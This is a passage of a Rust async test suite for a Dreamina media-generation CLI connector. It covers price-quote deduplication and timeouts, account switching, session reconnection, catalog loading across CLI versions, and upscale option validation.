    assert_eq!(failure.code.as_deref(), Some("MEDIA_AUTH_REJECTED"));
}

#[tokio::test]
async fn price_deduplicates_concurrent_identical_quotes() {
    struct HeldQuoteCli {
        inner: Arc<FakeCli>,
        reached_quote: Arc<tokio::sync::Notify>,
        release_quote: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HeldQuoteCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "quote".to_owned()]) {
                self.reached_quote.notify_one();
                self.release_quote.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let reached_quote = Arc::new(tokio::sync::Notify::new());
    let release_quote = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(HeldQuoteCli { inner: inner.clone(), reached_quote: reached_quote.clone(), release_quote: release_quote.clone() });
    let dreamina = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.models().await.unwrap();

    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let first = {
        let dreamina = dreamina.clone();
        let options = options.clone();
        tokio::spawn(async move { dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await })
    };
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, reached_quote.notified()).await.expect("first quote started");
    let second = dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]);
    futures::pin_mut!(second);
    assert!(futures::poll!(&mut second).is_pending(), "second caller should join the in-flight quote");
    release_quote.notify_one();

    let (first_res, second_res) = tokio::join!(first, second);
    assert_eq!(first_res.unwrap().unwrap(), 6);
    assert_eq!(second_res.unwrap(), 6);
    assert_eq!(inner.steps().iter().filter(|step| *step == "node create").count(), 1, "only one node create for identical concurrent prices");
    assert_eq!(inner.steps().iter().filter(|step| *step == "node quote").count(), 1, "only one node quote for identical concurrent prices");
}

#[tokio::test(start_paused = true)]
async fn price_times_out_promptly_and_cancels_in_flight_cli_call() {
    struct HangingQuoteCli {
        inner: Arc<FakeCli>,
        seen_cancel: Mutex<Option<CancellationToken>>,
    }
    #[async_trait]
    impl DreaminaCli for HangingQuoteCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "quote".to_owned()]) {
                *self.seen_cancel.lock().unwrap() = cancel.clone();
                if let Some(token) = cancel {
                    token.cancelled().await;
                } else {
                    std::future::pending::<()>().await;
                }
                return CliReply { exit: -1, timed_out: true, body: Value::Null, output: "canceled".to_owned() };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    // Block node deletion to also verify preview price never blocks on synchronous discard().
    inner.deletions.send_replace(false);
    let cli = Arc::new(HangingQuoteCli { inner: inner.clone(), seen_cancel: Mutex::default() });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.models().await.unwrap();
    dreamina.set_price_budget(Duration::from_millis(50));

    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let failure = tokio::time::timeout(mixdog_testkit::HANG_LIMIT, dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]))
        .await
        .expect("price should time out promptly without blocking on discard")
        .unwrap_err();
    assert_eq!(failure.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));

    let token = cli.seen_cancel.lock().unwrap().clone().expect("node quote should receive a CancellationToken");
    assert!(token.is_cancelled(), "in-flight CLI call token must be cancelled on deadline expiry");

    // Also verify a failed node create during preview pricing does not block on synchronous discard().
    inner.refuse_saves.store(true, Ordering::SeqCst);
    dreamina.set_price_budget(Duration::from_secs(5));
    let save_failure = tokio::time::timeout(
        mixdog_testkit::HANG_LIMIT,
        dreamina.price(("image", "seedream_4.5", ""), &json!({ "aspectRatio": "1:1", "resolution": "2K" }), Vec::new(), &[]),
    )
    .await
    .expect("preview price must not block on discard when node create fails")
    .unwrap_err();
    assert_eq!(save_failure.code.as_deref(), Some("MEDIA_UPSTREAM_FAILED"));
}

#[tokio::test(start_paused = true)]
async fn price_timeout_does_not_cancel_shared_canvas_creation_for_generation() {
    struct HeldCanvasCli {
        inner: Arc<FakeCli>,
        reached_canvas: Arc<tokio::sync::Notify>,
        release_canvas: Arc<tokio::sync::Notify>,
        canvas_cancel: Mutex<Option<CancellationToken>>,
    }
    #[async_trait]
    impl DreaminaCli for HeldCanvasCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["canvas".to_owned(), "create".to_owned()]) {
                *self.canvas_cancel.lock().unwrap() = cancel.clone();
                self.reached_canvas.notify_one();
                self.release_canvas.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let reached_canvas = Arc::new(tokio::sync::Notify::new());
    let release_canvas = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(HeldCanvasCli {
        inner: inner.clone(),
        reached_canvas: reached_canvas.clone(),
        release_canvas: release_canvas.clone(),
        canvas_cancel: Mutex::default(),
    });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.models().await.unwrap();
    dreamina.set_price_budget(Duration::from_millis(60));

    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let price_task = {
        let dreamina = dreamina.clone();
        let options = options.clone();
        tokio::spawn(async move { dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await })
    };
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, reached_canvas.notified()).await.expect("price started canvas create");

    // A real generation joins the same in-flight canvas creation.
    let gen_task = {
        let dreamina = dreamina.clone();
        tokio::spawn(async move { generate(&dreamina, ("image", "seedream_4.5"), options, Vec::new(), &[]).await })
    };

    // Preview price times out promptly without cancelling the shared canvas creation.
    let price_err = tokio::time::timeout(mixdog_testkit::HANG_LIMIT, price_task).await.expect("price timed out").unwrap().unwrap_err();
    assert_eq!(price_err.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));
    assert!(cli.canvas_cancel.lock().unwrap().is_none(), "shared canvas create must not bind a preview cancel token");

    // Once canvas creation finishes, the real generation succeeds cleanly.
    release_canvas.notify_one();
    let media = tokio::time::timeout(mixdog_testkit::HANG_LIMIT, gen_task).await.expect("generation finished").unwrap().unwrap();
    assert_eq!(media.credits, Some(6));
    assert_eq!(inner.steps().iter().filter(|step| *step == "canvas create").count(), 1);
}

#[tokio::test(start_paused = true)]
async fn price_timeout_during_node_create_cancels_cli_and_schedules_background_discard() {
    struct HangingCreateCli {
        inner: Arc<FakeCli>,
        seen_cancel: Mutex<Option<CancellationToken>>,
        seen_node: Mutex<Option<String>>,
    }
    #[async_trait]
    impl DreaminaCli for HangingCreateCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "create".to_owned()]) {
                *self.seen_cancel.lock().unwrap() = cancel.clone();
                *self.seen_node.lock().unwrap() = Some(value_of(&args, "--node-id").to_owned());
                if let Some(token) = cancel {
                    token.cancelled().await;
                } else {
                    std::future::pending::<()>().await;
                }
                return CliReply { exit: -1, timed_out: true, body: Value::Null, output: "canceled".to_owned() };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(HangingCreateCli { inner: inner.clone(), seen_cancel: Mutex::default(), seen_node: Mutex::default() });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.models().await.unwrap();
    dreamina.set_price_budget(Duration::from_millis(50));

    let failure = tokio::time::timeout(
        mixdog_testkit::HANG_LIMIT,
        dreamina.price(("image", "seedream_4.5", ""), &json!({ "aspectRatio": "16:9", "resolution": "2K" }), Vec::new(), &[]),
    )
    .await
    .expect("price timed out during node create")
    .unwrap_err();
    assert_eq!(failure.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));

    let token = cli.seen_cancel.lock().unwrap().clone().expect("node create should receive a CancellationToken");
    assert!(token.is_cancelled(), "node create CLI token must be cancelled on price timeout");
    let node_id = cli.seen_node.lock().unwrap().clone().expect("node create should have a node id");

    let mut deleted = inner.deleted.subscribe();
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, deleted.wait_for(|nodes| nodes.contains(&node_id)))
        .await
        .expect("background discard must delete a preview node that timed out during node create")
        .unwrap();
}

#[tokio::test(start_paused = true)]
async fn stale_canvas_creation_does_not_overwrite_switched_account_canvas() {
    struct SwitchingCanvasCli {
        inner: Arc<FakeCli>,
        account: Mutex<String>,
        creates: std::sync::atomic::AtomicUsize,
        reached_first_create: Arc<tokio::sync::Notify>,
        release_first_create: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for SwitchingCanvasCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["auth".to_owned(), "account".to_owned()]) {
                let name = self.account.lock().unwrap().clone();
                return CliReply {
                    exit: 0,
                    timed_out: false,
                    body: json!({ "ok": true, "data": { "displayName": name, "availableCredits": 100, "isVip": true } }),
                    output: String::new(),
                };
            }
            if args.starts_with(&["canvas".to_owned(), "create".to_owned()]) {
                let n = self.creates.fetch_add(1, Ordering::SeqCst);
                if n == 0 {
                    self.reached_first_create.notify_one();
                    self.release_first_create.notified().await;
                    return CliReply {
                        exit: 0,
                        timed_out: false,
                        body: json!({ "ok": true, "data": { "project": { "projectId": "proj_account_a", "webUrl": "https://example.test/a" } } }),
                        output: String::new(),
                    };
                }
                return CliReply {
                    exit: 0,
                    timed_out: false,
                    body: json!({ "ok": true, "data": { "project": { "projectId": "proj_account_b", "webUrl": "https://example.test/b" } } }),
                    output: String::new(),
                };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let reached_first = Arc::new(tokio::sync::Notify::new());
    let release_first = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(SwitchingCanvasCli {
        inner,
        account: Mutex::new("user-a".to_owned()),
        creates: std::sync::atomic::AtomicUsize::new(0),
        reached_first_create: reached_first.clone(),
        release_first_create: release_first.clone(),
    });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.models().await.unwrap();
    dreamina.set_price_budget(Duration::from_millis(50));

    // Account A starts a preview price whose canvas create hangs and outlives the preview timeout.
    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let err = dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));
    // Wait until Account A's canvas create is actually in flight (already notified before timeout or right after).
    let _ = tokio::time::timeout(mixdog_testkit::HANG_LIMIT, reached_first.notified()).await;

    // Switch to Account B, connect it, and create B's canvas via a normal price check.
    *cli.account.lock().unwrap() = "user-b".to_owned();
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.set_price_budget(Duration::from_secs(5));
    assert_eq!(dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await.unwrap(), 6);
    let saved_path = dir.path().join("media").join("dreamina.json");
    let saved_before: Value = serde_json::from_slice(&std::fs::read(&saved_path).unwrap()).unwrap();
    assert_eq!(saved_before["projectId"], "proj_account_b");

    // Release Account A's stale canvas create; it must NOT overwrite Account B's saved canvas.
    release_first.notify_one();
    tokio::time::sleep(Duration::from_millis(50)).await;
    let saved_after: Value = serde_json::from_slice(&std::fs::read(&saved_path).unwrap()).unwrap();
    assert_eq!(saved_after["projectId"], "proj_account_b", "stale canvas create from Account A must not clobber Account B");
}

#[tokio::test]
async fn reconnect_with_expired_cli_session_clears_stale_credentials_and_starts_sign_in() {
    struct GatedAuthWaitCli {
        inner: Arc<FakeCli>,
        wait_started: Arc<tokio::sync::Notify>,
        release_wait: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for GatedAuthWaitCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["auth".to_owned(), "wait".to_owned()]) {
                self.wait_started.notify_one();
                self.release_wait.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let wait_started = Arc::new(tokio::sync::Notify::new());
    let release_wait = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(GatedAuthWaitCli { inner: inner.clone(), wait_started: wait_started.clone(), release_wait: release_wait.clone() });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert!(!dreamina.models().await.unwrap().is_empty());

    // Simulate a stale credential store: `auth status` still reports `loggedIn: true`, while
    // `auth account` and `model list` exit 11 (`EXIT_LOGIN_REQUIRED`).
    inner.session_expired.store(true, Ordering::SeqCst);
    let stale_status = dreamina.status().await;
    assert_eq!(
        (stale_status["connected"].as_bool(), stale_status["signedIn"].as_bool(), stale_status["needsReconnect"].as_bool()),
        (Some(false), Some(false), Some(true)),
        "{stale_status}"
    );
    let catalog_err = dreamina.refresh_models().await.unwrap_err();
    assert_eq!(catalog_err.code.as_deref(), Some("MEDIA_AUTH_REJECTED"));

    // Clicking Reconnect (`{ connected: true }`) must verify the session, clear the stale credentials
    // with `auth logout`, and start a real device sign-in instead of reusing the dead session.
    let before = inner.calls().len();
    let reconnecting = dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert_eq!(reconnecting["connected"], false, "expired session must not be marked connected before sign-in completes: {reconnecting}");
    assert_eq!(reconnecting["signIn"]["code"], "ABCD-1234", "Reconnect must surface the device sign-in challenge: {reconnecting}");
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, wait_started.notified()).await.expect("auth wait started");

    let reconnect_steps: Vec<String> = inner.calls()[before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
    let logout_pos = reconnect_steps.iter().position(|s| s == "auth logout").expect("auth logout must clear stale CLI session");
    let login_pos = reconnect_steps.iter().position(|s| s == "auth login").expect("auth login must start real sign-in");
    assert!(logout_pos < login_pos, "auth logout must precede auth login: {reconnect_steps:?}");

    // Completing OAuth finishes sign-in, restores live status and catalog, and persists across restart.
    release_wait.notify_one();
    let deadline = tokio::time::Instant::now() + mixdog_testkit::HANG_LIMIT;
    loop {
        let s = dreamina.status().await;
        if s["connected"] == true && s["signedIn"] == true && s["needsReconnect"] == false {
            break;
        }
        assert!(tokio::time::Instant::now() < deadline, "connector did not become live after sign-in: {s}");
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let models = dreamina.models().await.expect("catalog must load after real sign-in");
    assert!(models.iter().any(|row| row["type"] == "image"));

    let restarted = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    let after_restart = restarted.status().await;
    assert_eq!(
        (after_restart["connected"].as_bool(), after_restart["signedIn"].as_bool(), after_restart["needsReconnect"].as_bool()),
        (Some(true), Some(true), Some(false)),
        "{after_restart}"
    );
    assert!(restarted.models().await.expect("catalog must stay valid after restart").iter().any(|row| row["type"] == "image"));
}

#[tokio::test]
async fn slow_cli_reads_keep_default_process_timeout_and_partial_warning_backs_off_rereads() {
    struct SlowCli {
        inner: Arc<FakeCli>,
        min_required_timeout: Duration,
        recorded: Mutex<Vec<(String, Duration)>>,
        fail_audio: AtomicBool,
    }
    #[async_trait]
    impl DreaminaCli for SlowCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            self.recorded.lock().unwrap().push((step, timeout));
            // Simulate a slow-but-working CLI whose calls take 30s (> old 20s READ_TIMEOUT, < 90s DEFAULT_PROCESS_TIMEOUT).
            if timeout < self.min_required_timeout {
                return CliReply { exit: -1, timed_out: true, body: Value::Null, output: "timed out".to_owned() };
            }
            if self.fail_audio.load(Ordering::SeqCst) && args == ["model", "list", "--type", "audio"] {
                self.inner.calls.lock().unwrap().push(args);
                return CliReply {
                    exit: 1,
                    timed_out: false,
                    body: json!({ "ok": false, "error": { "message": "audio list temporarily unavailable" } }),
                    output: String::new(),
                };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(SlowCli {
        inner: inner.clone(),
        min_required_timeout: Duration::from_secs(30),
        recorded: Mutex::default(),
        fail_audio: AtomicBool::new(false),
    });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);

    // 1. A slow CLI (30s per call) must succeed on connect(), status(), and models() with DEFAULT_PROCESS_TIMEOUT (90s).
    let status = dreamina.set(&json!({ "connected": true })).await.expect("slow auth status/account must not fail connect");
    assert_eq!(status["connected"], true);
    let (rows, warning) = dreamina.models_with_warning().await.expect("slow model/voice list must yield a catalog");
    assert!(warning.is_none());
    assert!(rows.iter().any(|row| row["type"] == "image"));
    assert!(rows.iter().any(|row| row["type"] == "video"));
    assert!(rows.iter().any(|row| row["type"] == "audio"));

    let recorded = cli.recorded.lock().unwrap().clone();
    for step in ["auth status", "auth account", "model list", "voice list"] {
        let matching: Vec<Duration> = recorded.iter().filter(|(seen, _)| seen == step).map(|(_, d)| *d).collect();
        assert!(!matching.is_empty(), "expected `{step}` to be called");
        assert!(
            matching.iter().all(|timeout| *timeout == DEFAULT_PROCESS_TIMEOUT),
            "all `{step}` calls must use DEFAULT_PROCESS_TIMEOUT ({DEFAULT_PROCESS_TIMEOUT:?}), got {matching:?}"
        );
    }

    // 2. A partial catalog warning must NOT trigger an unbounded stream of background re-reads on every models() call.
    let dir2 = tempfile::tempdir().unwrap();
    let inner2 = FakeCli::new(6);
    let cli2 = Arc::new(SlowCli {
        inner: inner2.clone(),
        min_required_timeout: Duration::from_secs(30),
        recorded: Mutex::default(),
        fail_audio: AtomicBool::new(true),
    });
    let dreamina2 = stationary(cli2.clone(), dir2.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();

    let (partial, warning) = dreamina2.models_with_warning().await.expect("partial catalog should still return surviving kinds");
    assert!(warning.is_some());
    assert!(partial.iter().any(|row| row["type"] == "image"));
    let model_list_count = || inner2.steps().iter().filter(|step| *step == "model list").count();
    let after_first_load = model_list_count();
    assert_eq!(after_first_load, 3, "initial load reads image, video, audio once");

    // Repeated models()/models_with_warning() calls inside the 60s cooldown must not spawn more reads.
    for _ in 0..5 {
        let (cached, warn) = dreamina2.models_with_warning().await.unwrap();
        assert!(warn.is_some());
        assert_eq!(cached.len(), partial.len());
        let _ = dreamina2.models().await.unwrap();
        tokio::task::yield_now().await;
    }
    assert_eq!(model_list_count(), after_first_load, "partial warning must back off instead of spawning a re-read on every models() call");

    // Explicit refresh_models() still works immediately when the user reloads models.
    cli2.fail_audio.store(false, Ordering::SeqCst);
    let recovered = dreamina2.refresh_models().await.expect("explicit refresh must recover immediately");
    assert!(recovered.iter().any(|row| row["type"] == "audio"));
    assert!(dreamina2.models_with_warning().await.unwrap().1.is_none());
}

/// A connection to a CLI that answers as 1.5.2 does.
async fn connected_newer(price: i64) -> (tempfile::TempDir, Arc<FakeCli>, Arc<Dreamina>) {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(price);
    cli.newer.store(true, Ordering::SeqCst);
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    (dir, cli, dreamina)
}

/// CLI 1.5 answers only `model ls` and `voice ls`; its schema names them, and every model and voice still loads.
#[tokio::test]
async fn a_cli_from_1_5_lists_its_models_and_voices_by_the_word_its_schema_names() {
    let (_dir, cli, dreamina) = connected_newer(6).await;
    let rows = dreamina.models().await.expect("CLI 1.5 lists its models with `model ls`");
    assert!(rows.iter().any(|row| row["model"] == "seedream_5.5"), "{rows:?}");
    let speech = rows.iter().find(|row| row["model"] == "legacy_tts").expect("a voice-only model stays once its voices load");
    assert_eq!(speech["voices"].as_array().map(Vec::len), Some(2));
    let steps = cli.steps();
    assert!(steps.contains(&"model ls".to_owned()) && steps.contains(&"voice ls".to_owned()), "{steps:?}");
    assert!(!steps.iter().any(|step| step == "model list" || step == "voice list"), "{steps:?}");
}

/// From CLI 1.5 text reading names its voice by a required `--voice-id`: a chosen voice reads in it, and speech
/// with no voice chosen is not sent to the reading that needs one.
#[tokio::test]
async fn speech_that_names_its_voice_by_a_required_voice_id_reads_in_the_chosen_voice() {
    let row = speech_row_1_5();
    assert_eq!(mode_for(&row, Counts::default(), None, true).expect("text reading takes the chosen voice")["scenario"], "text-reading");
    assert_eq!(mode_for(&row, Counts::default(), None, false).unwrap()["scenario"], "omni-dubbing");
    assert_eq!(project(&[plain_speech_row_1_5()]).audio[0].controls["voiceRequired"], true);

    let (_dir, cli, dreamina) = connected_newer(6).await;
    generate(&dreamina, ("audio", "seed_audio_v1"), json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    let create = cli.call_of("node create");
    assert!(create.contains(&"--scenario=text-reading".to_owned()) && create.contains(&"--voice-id=1921".to_owned()), "{create:?}");
}

/// A mix of references the CLI keeps apart by `mutuallyExclusiveTypeGroups` is refused before anything is
/// uploaded or saved; each type it allows together still goes.
#[tokio::test]
async fn references_the_cli_keeps_apart_by_groups_are_refused_before_anything_is_sent() {
    let row = grouped_speech_row();
    assert!(mode_for(&row, Counts { audio: 1, video: 1, ..Counts::default() }, None, false).is_some(), "audio and video go together");
    assert!(mode_for(&row, Counts { image: 1, video: 1, ..Counts::default() }, None, false).is_none());

    let (_dir, cli, dreamina) = connected_newer(6).await;
    let voice = [clip("audio", "audio/mpeg", None)];
    let refusal = generate(&dreamina, ("audio", "seed_audio_v1_5"), json!({}), vec![finished_image().await], &voice).await.unwrap_err();
    assert_eq!(refusal.code.as_deref(), Some("MEDIA_TOO_MANY_REFERENCES"), "{}", refusal.message);
    assert!(!cli.steps().iter().any(|step| step == "resource upload" || step == "node create"), "{:?}", cli.steps());
}

/// A model that names its own background (Seedream 5.5 on CLI 1.5.2) offers opaque and transparent and is asked for
/// it, with no cutout after; a model without one keeps the cutout, which Studio prices as extra.
#[tokio::test]
async fn a_model_that_makes_its_own_background_is_asked_for_it_and_nothing_is_cut_out() {
    let (_dir, cli, dreamina) = connected_newer(6).await;
    let projected = project(&dreamina.models().await.unwrap());
    let own = projected.image.iter().find(|model| model.id == "seedream_5.5").unwrap();
    assert_eq!(own.controls["background"], json!(["auto", "opaque", "transparent"]));
    assert!(own.controls.get("backgroundByCutout").is_none());
    let cut = projected.image.iter().find(|model| model.id == "seedream_4.5").unwrap();
    assert_eq!((cut.controls["background"].clone(), cut.controls["backgroundByCutout"].clone()), (json!(["auto", "transparent"]), json!(true)));

    // A limit at the price leaves no room for a cutout, but a picture that makes its own background fits.
    dreamina.set(&json!({ "creditLimit": 6 })).await.unwrap();
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" });
    let media = generate(&dreamina, ("image", "seedream_5.5"), options, Vec::new(), &[]).await.unwrap();
    assert_eq!(media.credits, Some(6));
    assert!(cli.call_of("node create").contains(&"--background=transparent".to_owned()), "{:?}", cli.call_of("node create"));
    assert!(!cli.steps().iter().any(|step| step == "node cutout"));
    generate(&dreamina, ("image", "seedream_5.5"), json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "opaque" }), Vec::new(), &[]).await.unwrap();
    assert!(cli.last_of("node create").contains(&"--background=opaque".to_owned()));
}

/// An upscale offers what the installed CLI's own contract accepts: the plain upscale beside the smart one, its
/// detail strength and the upscale models the service names; each reaches the CLI as given, and a combination
/// the CLI refuses runs nothing.
#[tokio::test]
async fn an_upscale_takes_the_kinds_details_and_models_the_installed_cli_accepts() {
    let (_dir, cli, dreamina) = connected(8).await;
    let projected = project(&dreamina.models().await.unwrap());
    assert_eq!(
        edit_offers("image", &projected.image[0].controls),
        [
            json!({ "model": EDIT_UPSCALE, "sources": 20, "resolution": ["2K", "4K", "8K"], "mode": ["normal", "pro"],
                "detail": { "min": 1, "max": 100, "default": 50 }, "upscaleModel": ["image_upscale_paz"] }),
            json!({ "model": EDIT_CUTOUT, "sources": 20 })
        ]
    );
    assert_eq!(
        edit_offers("video", &projected.video[0].controls),
        [
            json!({ "model": EDIT_UPSCALE, "sources": 20, "resolution": ["2K", "4K"], "upscaleModel": ["video_upscale_paz", "video_upscale_mediakit_fast"] }),
            json!({ "model": EDIT_INTERPOLATE, "sources": 20, "fps": ["30", "60"] }),
            json!({ "model": EDIT_DEPTH, "sources": 20, "resolution": ["480p", "720p"] }),
            json!({ "model": EDIT_PROMOTE })
        ]
    );

    let upscaled = |options: Value| {
        let dreamina = dreamina.clone();
        async move { edit_image(&dreamina, EDIT_UPSCALE, options, "an orange cat").await }
    };
    upscaled(json!({ "mode": "normal" })).await.unwrap();
    let plain = cli.last_of("node upscale");
    assert!(plain.contains(&"--mode=normal".to_owned()) && !plain.iter().any(|arg| arg.starts_with("--resolution")), "{plain:?}");
    upscaled(json!({ "resolution": "4K", "detail": 70 })).await.unwrap();
    let detailed = cli.last_of("node upscale");
    for flag in ["--mode=pro", "--resolution=4K", "--detail=70"] {
        assert!(detailed.contains(&flag.to_owned()), "{flag} in {detailed:?}");
    }
    upscaled(json!({ "resolution": "8K", "upscaleModel": "image_upscale_paz" })).await.unwrap();
    assert!(cli.last_of("node upscale").contains(&"--model=image_upscale_paz".to_owned()));

    let runs = || cli.steps().iter().filter(|step| *step == "node upscale").count();
    let before = runs();
    for (options, message) in [
        (json!({ "mode": "normal", "resolution": "4K" }), "A normal upscale takes no resolution; it keeps its own size."),
        (json!({ "resolution": "4K", "detail": 101 }), "This rework takes detail 1 to 100."),
        (json!({ "resolution": "4K", "detail": 70, "upscaleModel": "image_upscale_paz" }), "An upscale takes a detail strength or an upscale model, not both."),
        (json!({ "resolution": "4K", "upscaleModel": "image_upscale_other" }), "This rework takes upscaleModel image_upscale_paz."),
    ] {
        let refusal = upscaled(options).await.unwrap_err();
        assert_eq!((refusal.message.as_str(), refusal.code.as_deref()), (message, Some("MEDIA_OPTION_UNSUPPORTED")));
    }
    assert_eq!(runs(), before, "a refused upscale runs nothing");

    let source = [clip("video", "video/mp4", None)];
    generate(&dreamina, ("video", EDIT_UPSCALE), json!({ "resolution": "4K", "upscaleModel": "video_upscale_paz" }), Vec::new(), &source).await.unwrap();
    assert!(cli.last_of("node upscale").contains(&"--model=video_upscale_paz".to_owned()));
}

/// A CLI answering `schema` with its own tree in place of the fake's: what Mixdog offers follows what it states.
struct StatedSchema {
    inner: Arc<FakeCli>,
    schema: Value,
}

#[async_trait]
impl DreaminaCli for StatedSchema {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args == ["schema"] {
            self.inner.calls.lock().unwrap().push(args);
            return ok(self.schema.clone());
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A setting the installed CLI's schema does not declare is neither offered nor sent, and a CLI that lists its
/// models by neither word Mixdog knows says so instead of failing on a guess.
#[tokio::test]
async fn a_setting_the_installed_cli_does_not_declare_is_not_offered() {
    let mut schema = schema_tree(false);
    let upscale = schema["subcommands"][2]["subcommands"][0]["subcommands"][0]["flags"].as_array_mut().unwrap();
    upscale.retain(|flag| flag["name"] != "detail" && flag["name"] != "model");
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(8);
    let cli = Arc::new(StatedSchema { inner: inner.clone(), schema });
    let dreamina = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let projected = project(&dreamina.models().await.unwrap());
    assert_eq!(
        edit_offers("image", &projected.image[0].controls)[0],
        json!({ "model": EDIT_UPSCALE, "sources": 20, "resolution": ["2K", "4K", "8K"], "mode": ["normal", "pro"] })
    );
